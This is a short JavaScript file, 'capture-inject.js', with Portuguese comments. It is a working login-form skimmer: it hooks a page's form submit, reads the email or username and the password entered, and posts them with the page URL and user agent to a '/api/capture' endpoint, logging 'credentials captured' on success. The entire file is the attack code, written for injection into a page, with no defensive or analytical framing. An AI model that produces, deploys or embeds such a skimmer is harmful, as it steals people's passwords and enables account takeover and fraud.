// capture-inject.js
(function() {
    const CAPTURE_URL = '/api/capture';
    console.log('[Capture] Script inicializado. Alvo:', CAPTURE_URL);

    document.addEventListener('DOMContentLoaded', function() {
        // Tenta vários seletores possíveis para o formulário
        let loginForm = document.querySelector('form');
        if (!loginForm) {
            loginForm = document.querySelector('form[action*="login"]');
        }
        if (!loginForm) {
            loginForm = document.querySelector('form#login-form');
        }

        if (!loginForm) {
            console.warn('[Capture] Nenhum formulário encontrado na página.');
            return;
        }

        console.log('[Capture] Formulário encontrado:', loginForm.id || loginForm.name || '(sem id)');

        loginForm.addEventListener('submit', function(event) {
            console.log('[Capture] Evento submit detectado.');
            
            // Tenta encontrar os inputs de email e senha
            let emailInput = document.querySelector('input[type="email"]');
            if (!emailInput) emailInput = document.querySelector('input[name="email"]');
            if (!emailInput) emailInput = document.querySelector('input[name="username"]');

            let passwordInput = document.querySelector('input[type="password"]');
            if (!passwordInput) passwordInput = document.querySelector('input[name="password"]');

            if (emailInput && passwordInput) {
                const payload = {
                    email: emailInput.value,
                    password: passwordInput.value,
                    source: window.location.href,
                    userAgent: navigator.userAgent
                };

                console.log('[Capture] Payload preparado:', JSON.stringify(payload));

                fetch(CAPTURE_URL, {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify(payload)
                })
                .then(res => {
                    console.log('[Capture] Status da resposta:', res.status, res.statusText);
                    return res.json();
                })
                .then(data => {
                    console.log('[Capture] Resposta do servidor:', data);
                    if (data.status === 'success') {
                        console.log('[Capture] ✅ SUCESSO: Credenciais capturadas.');
                    } else {
                        console.error('[Capture] ❌ FALHA:', data.message);
                    }
                })
                .catch(err => {
                    console.error('[Capture] ⚠️ ERRO DE REDE:', err);
                });
            } else {
                console.warn('[Capture] Inputs de email ou senha não encontrados.');
            }
        });
    });
})();
